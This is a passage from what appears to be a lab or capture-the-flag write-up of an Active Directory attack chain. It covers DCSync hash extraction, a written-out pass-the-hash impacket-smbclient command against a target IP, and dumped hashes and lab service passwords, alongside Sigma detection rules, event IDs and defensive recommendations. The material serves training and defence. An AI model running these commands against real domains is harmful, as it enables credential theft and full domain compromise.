[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:05ea25098d1b3bf62d7b321d03235a52:::
                                                    └── DOMAIN NTDS hash
```

| Hash Source | Hash Value | What It Is |
|-------------|-----------|------------|
| **Local SAM** | `9082b9fc61a3a3df41627a59561e6e56` | The machine's **local** Administrator account (DSRM password) |
| **Domain (NTDS)** | `05ea25098d1b3bf62d7b321d03235a52` | The **Domain** Administrator account from NTDS.DIT |

**Why they differ:**
- Every Windows machine has a **local** SAM database (`C:\Windows\System32\config\SAM`) containing local accounts
- Domain Controllers also have the **NTDS.DIT** database containing all domain accounts
- The local Administrator on a DC is the **Directory Services Restore Mode (DSRM)** account, used to boot the DC into recovery mode
- These are **completely separate accounts** with **different passwords and hashes**
- For domain authentication (login, PtH, etc.), you need the **domain hash**, not the local SAM hash

**Rule:** Always use `-just-dc-user` or `-just-dc` to explicitly request domain credentials via DCSync. If you need everything, look at the section headers in the output (`Dumping local SAM hashes` vs `Using the DRSUAPI method`) to identify which hash is which.

### DCSync Detection

DCSync generates specific Windows event logs that SOC analysts should monitor:

| Event ID | Log | Description |
|----------|-----|-------------|
| **4662** | Security | An operation was performed on an object — look for the GUID `{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}` (DS-Replication-Get-Changes-All) |
| **4624** | Security | Logon event for the account performing DCSync |
| **Alert** | Network | DRSUAPI traffic from a non-DC IP address |

**Sigma rule concept for DCSync detection:**
```yaml
title: DCSync Attack Detected
detection:
  selection:
    EventID: 4662
    Properties|contains:
      - '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2'  # DS-Replication-Get-Changes-All
      - '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2'  # DS-Replication-Get-Changes
  filter:
    SubjectUserName|endswith: '$'  # Exclude computer accounts (legitimate DC replication)
  condition: selection and not filter
```

**Answer:** `05ea25098d1b3bf62d7b321d03235a52`

---

## Mission 7/7 — Accessing the Domain Controller

**Objective:** Use the Administrator hash to access the DC and find a password file on C:\.

### How Pass-the-Hash Works

Pass-the-Hash (PtH) exploits a fundamental property of NTLM authentication: **the server never sees the plaintext password**. During NTLM authentication, the client proves knowledge of the password by computing a response based on the **NT hash** and a server-provided challenge. If you have the NT hash, you can compute valid responses without ever knowing the password.

**PtH Authentication Flow:**
```
Attacker (has NT hash)              Target Server
  │                                    │
  │  1. NEGOTIATE                      │
  │───────────────────────────────────>│
  │                                    │
  │  2. CHALLENGE (8-byte nonce)       │
  │<───────────────────────────────────│
  │                                    │
  │  3. AUTHENTICATE                   │
  │  Response = HMAC-MD5(NT_hash,      │
  │    HMAC-MD5(NT_hash, uppercase     │
  │    username + domain) + challenge   │
  │    + client_challenge)             │
  │───────────────────────────────────>│
  │                                    │
  │  Server validates against DC       │
  │  (or local SAM) using the same     │
  │  computation with stored hash      │
  │                                    │
  │  4. ACCESS GRANTED                 │
  │<───────────────────────────────────│
```

The attacker never needed the plaintext password — the NT hash is sufficient to compute the NTLM response.

### PtH vs Pass-the-Ticket vs Overpass-the-Hash

| Technique | Protocol | What You Need | What You Get | Detection Difficulty |
|-----------|----------|---------------|--------------|---------------------|
| **Pass-the-Hash (PtH)** | NTLM | NT hash | NTLM authentication | Moderate — anomalous NTLM usage |
| **Pass-the-Ticket (PtT)** | Kerberos | Stolen TGT or TGS ticket | Kerberos authentication | Harder — legitimate-looking Kerberos |
| **Overpass-the-Hash (OPtH)** | Kerberos (via NTLM) | NT hash | Full Kerberos TGT | Hardest — appears as normal Kerberos auth |

**Overpass-the-Hash** is particularly powerful: it uses the NT hash to request a legitimate Kerberos TGT, which then works with Kerberos-only services. This bypasses defenses that block NTLM while still starting from just a hash.

### Why SMB Signing Doesn't Prevent PtH

This is a common misconception. SMB signing prevents **relay attacks**, not **direct authentication:**

| Attack | How It Works | Signing Impact |
|--------|-------------|----------------|
| **NTLM Relay** | Attacker **forwards** someone else's authentication to a third server | **BLOCKED** — the relayed packet's signature is invalid for the third server's session |
| **Pass-the-Hash** | Attacker **directly authenticates** to the target using the hash | **NOT BLOCKED** — PtH establishes its own session and correctly signs all packets |

SMB signing validates that packets weren't tampered with in transit. PtH doesn't tamper with packets — it creates a legitimate session from scratch.

### PtH Tool Comparison

| Tool | Protocol | Shell Type | Use Case |
|------|----------|-----------|----------|
| `impacket-smbclient` | SMB | Interactive SMB shell | File browsing, download, upload |
| `impacket-psexec` | SMB (service creation) | cmd.exe as SYSTEM | Full command execution; creates a service (noisy) |
| `impacket-wmiexec` | WMI (DCOM) | Semi-interactive cmd.exe | Command execution; less artifacts than psexec |
| `impacket-atexec` | Task Scheduler | Single command execution | One-off commands; uses scheduled tasks |
| `impacket-dcomexec` | DCOM | Semi-interactive cmd.exe | Similar to wmiexec; different COM objects |
| `evil-winrm` | WinRM (5985/5986) | PowerShell | Full PowerShell session; file transfer built-in |
| `xfreerdp` | RDP (3389) | GUI desktop | Full desktop; requires `/pth:` flag |

### The Command

```bash
impacket-smbclient securityplus.local/Administrator@54.78.151.69 \
  -hashes aad3b435b51404eeaad3b435b51404ee:05ea25098d1b3bf62d7b321d03235a52
```

**Parameter breakdown:**
| Parameter | Meaning |
|-----------|---------|
| `securityplus.local/Administrator` | Domain\username to authenticate as |
| `@54.78.151.69` | Target IP |
| `-hashes LM:NT` | Pass-the-Hash — provide the LM and NT hashes instead of a password |

The LM hash (`aad3b435b51404eeaad3b435b51404ee`) is the empty/disabled LM hash and is required by the tool's format even though LM authentication is disabled.

### Navigating the File System

```
# shares
ADMIN$
C$
IPC$
NETLOGON
SYSVOL

# use C$
# ls
```

**Administrative shares:**
| Share | Description |
|-------|-------------|
| `C$` | Default administrative share mapping to C:\ drive |
| `ADMIN$` | Maps to `C:\Windows` — used for remote administration |
| `IPC$` | Inter-Process Communication — used for RPC and named pipes |
| `NETLOGON` | Contains logon scripts; replicated between DCs |
| `SYSVOL` | Contains GPOs, scripts, and other AD replication data |

```
# ls
drw-rw-rw-     0  <date>  .
drw-rw-rw-     0  <date>  ..
drw-rw-rw-     0  <date>  PerfLogs
drw-rw-rw-     0  <date>  Program Files
drw-rw-rw-     0  <date>  Program Files (x86)
drw-rw-rw-     0  <date>  Users
drw-rw-rw-     0  <date>  Windows
-rw-rw-rw-   484  <date>  passwords.txt

# cat passwords.txt
```

Found `passwords.txt` (484 bytes) in the root of C:\.

### Contents of passwords.txt

```
SecurityPlus Service Credentials

1. Service Name: SecureVault
   Username: vaultUser01
   Password: Vp@ssw0rd2024!

2. Service Name: SafeNetScan
   Username: scanAgent47
   Password: SnScan$2024#Agent

3. Service Name: DataGuardian
   Username: guardData03
   Password: Dg#2024Secure!

4. Service Name: EncryptorElite
   Username: eliteUser04
   Password: EeEncrypt!2024

5. Service Name: PrivacyProtector
   Username: privacyUser05
   Password: Pp#2024Protect!
```

**Security observations about the password file:**
- Plaintext credentials stored on the C:\ root of a Domain Controller — a severe security violation
- In a real environment, this would indicate poor secrets management practices
- These should be stored in a secrets vault (HashiCorp Vault, Azure Key Vault, CyberArk) or at minimum encrypted
- An attacker gaining DC access would immediately harvest these for lateral movement to those services

**Answer:** Contents of passwords.txt

---

## Full Tools Table

| Tool | Version | Purpose | Protocol | MITRE ATT&CK Technique |
|------|---------|---------|----------|------------------------|
| nxc (NetExec) | 1.1+ | SMB/LDAP enumeration, password spraying, credential validation | SMB, LDAP | T1046, T1110.003 |
| nmap | 7.94+ | Port scanning, service detection, NSE script execution | TCP/UDP | T1046 |
| rpcclient | 4.18+ (Samba) | RPC-based domain/group/user enumeration | SMB/RPC | T1087.002 |
| impacket-GetNPUsers | 0.12+ | AS-REP Roasting — find and exploit accounts without pre-auth | Kerberos | T1558.004 |
| hashcat | 6.2+ | GPU-accelerated password hash cracking | Local | T1110.002 |
| impacket-secretsdump | 0.12+ | DCSync — extract domain credentials via DRSUAPI replication | DRSUAPI/RPC | T1003.006 |
| impacket-smbclient | 0.12+ | Interactive SMB file access with Pass-the-Hash support | SMB | T1021.002 |

---

## Defense Recommendations

### Per-Mission Defenses

| Mission | Attack | Detection | Prevention |
|---------|--------|-----------|------------|
| 1 — Domain Discovery | SMB null session enumeration | Monitor for anonymous logon events (Event ID 4624, Logon Type 3, anonymous) | Disable null sessions: `RestrictAnonymous=2` in registry; enable "Restrict anonymous access to Named Pipes and Shares" GPO |
| 2 — Time Discovery | Kerberos enumeration | Monitor for unusual Kerberos AS-REQ patterns | Restrict Kerberos enumeration via firewall rules; limit port 88 to domain-joined hosts |
| 3 — Password Spray | Credential brute force | Monitor Event ID 4625 (failed logons); SIEM correlation for distributed spray patterns | Strong password policy (14+ chars, complexity); smart lockout (Azure AD); MFA on all accounts |
| 4 — Group Enum | LDAP reconnaissance | Monitor LDAP query patterns; audit Event ID 4662 for unusual directory reads | Limit LDAP access to authorized hosts; implement LDAP signing; tiered administration |
| 5 — AS-REP Roast | Kerberos pre-auth bypass | Monitor Event ID 4768 with pre-auth type 0 (no pre-auth); alert on AS-REP for accounts that should require pre-auth | Audit and remove DONT_REQUIRE_PREAUTH flag; use Managed Service Accounts (gMSAs) with strong auto-generated passwords |
| 6 — DCSync | Directory replication abuse | **Event ID 4662** with GUID `{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}` from non-DC source | Restrict Replicating Directory Changes rights to only DC accounts; monitor for replication from unexpected IPs; use PAM/tiered admin |
| 7 — Pass-the-Hash | NTLM hash reuse | Monitor Event ID 4624 (Logon Type 3) with NTLM authentication from unusual sources | Enforce Kerberos-only via GPO; enable Credential Guard (Windows 10/Server 2016+); LAPS for local admin passwords; Protected Users group |

### Holistic Recommendations

1. **Implement tiered administration** — Separate admin accounts for Tier 0 (DCs/AD), Tier 1 (servers), and Tier 2 (workstations)
2. **Enable Credential Guard** — Prevents extraction of NTLM hashes and Kerberos tickets from memory
3. **Deploy LAPS (Local Administrator Password Solution)** — Unique, rotating local admin passwords per machine
4. **Add privileged accounts to the Protected Users group** — Prevents NTLM authentication, forces Kerberos, reduces credential caching
5. **Implement MFA everywhere** — Especially for privileged accounts and remote access
6. **Monitor with EDR and SIEM** — Detection rules for all attack techniques in this lab
7. **Regular AD security assessments** — Run BloodHound, PingCastle, and Purple Knight quarterly

---

## Key Takeaways — SOC/Real-World Perspective

1. **nxc smb vs ldap protocol distinction** — Flags like `--groups` and `--admin-count` have been moved to the LDAP module in newer NetExec versions. If a flag does not work on SMB, try it on LDAP. Always check the tool's current documentation, as offensive tools evolve rapidly.

2. **Kerberos port 88 reveals server time** — The nmap default scripts (`-sC`) show `server time:` explicitly on port 88 (Kerberos), distinct from port 445's `smb2-time`. This matters for time synchronization before Kerberos attacks and can be used to detect clock skew issues.

3. **Password spraying requires --continue-on-success** — Without this flag, nxc stops after the first valid credential pair, potentially missing accounts with higher privileges. In a real engagement, finding all valid credentials is essential for complete attack surface mapping.

4. **Authenticated AS-REP Roasting is superior** — With valid credentials, `impacket-GetNPUsers` queries the entire domain via LDAP for accounts with DONT_REQUIRE_PREAUTH, finding vulnerable users that wouldn't be in any supplied wordlist. Always prefer authenticated mode.

5. **adminCount=1 identifies current and former privileged accounts** — The SDProp process sets this flag but never clears it automatically. This means `adminCount=1` accounts may retain elevated permissions even after removal from privileged groups, making them valuable targets.

6. **Local SAM hash ≠ Domain hash** — On a Domain Controller, the local SAM Administrator hash (DSRM account) is completely different from the Domain Administrator hash stored in NTDS.DIT. Always use `-just-dc-user` or `-just-dc` with secretsdump to explicitly request domain credentials via DCSync. Using the wrong hash will fail silently.

7. **Pass-the-Hash works despite SMB signing** — SMB signing prevents NTLM relay attacks (where authentication is forwarded to a third party) but does NOT prevent direct PtH authentication. PtH establishes a new, legitimate session and signs its own packets correctly.

8. **Defense in depth is essential** — This lab's attack chain shows how compromise cascades: a weak password (123456) → credential reuse/discovery → privilege escalation via Kerberos misconfig → full domain compromise via DCSync. Each step could have been detected or prevented with proper controls.

9. **Detection is possible at every stage** — From anonymous SMB enumeration (Event 4624 anonymous) to password spraying (Event 4625 patterns) to DCSync (Event 4662 with replication GUIDs), every technique leaves forensic evidence. SOC teams should build correlation rules for the full kill chain, not just individual events.

10. **Credential hygiene is the first line of defense** — The password `123456` on a domain account, `DONT_REQUIRE_PREAUTH` left enabled, and plaintext credentials stored on the DC's root — each alone would be a critical finding in a security audit. Together, they represent systemic failure in credential management.

---

## MITRE ATT&CK Mapping

| Mission | Technique ID | Technique Name | Tactic |
|---------|-------------|----------------|--------|
| 1 | T1046 | Network Service Discovery | Discovery |
| 1 | T1018 | Remote System Discovery | Discovery |
| 2 | T1124 | System Time Discovery | Discovery |
| 3 | T1110.003 | Password Spraying | Credential Access |
| 4 | T1087.002 | Domain Account Discovery | Discovery |
| 4 | T1069.002 | Domain Groups Discovery | Discovery |
| 5 | T1558.004 | AS-REP Roasting | Credential Access |
| 6 | T1110.002 | Password Cracking | Credential Access |
| 6 | T1003.006 | DCSync | Credential Access |
| 7 | T1550.002 | Pass the Hash | Lateral Movement |
| 7 | T1021.002 | SMB/Windows Admin Shares | Lateral Movement |
| 7 | T1083 | File and Directory Discovery | Discovery |
| 7 | T1552.001 | Credentials in Files | Credential Access |

---

## References

- **NetExec documentation:** https://www.netexec.wiki/
- **Impacket GitHub:** https://github.com/fortra/impacket
- **BloodHound:** https://github.com/BloodHoundAD/BloodHound
- **Microsoft — Active Directory Security Best Practices:** https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/best-practices-for-securing-active-directory
- **Microsoft — How to detect DCSync:** https://learn.microsoft.com/en-us/defender-for-identity/credential-access-alerts
- **MITRE ATT&CK — DCSync (T1003.006):** https://attack.mitre.org/techniques/T1003/006/
- **MITRE ATT&CK — AS-REP Roasting (T1558.004):** https://attack.mitre.org/techniques/T1558/004/
- **MITRE ATT&CK — Pass the Hash (T1550.002):** https://attack.mitre.org/techniques/T1550/002/
- **HackTricks — Active Directory Methodology:** https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html
- **ired.team — DCSync:** https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/dump-password-hashes-from-domain-controller-with-dcsync
- **Microsoft — AdminSDHolder and SDProp:** https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory
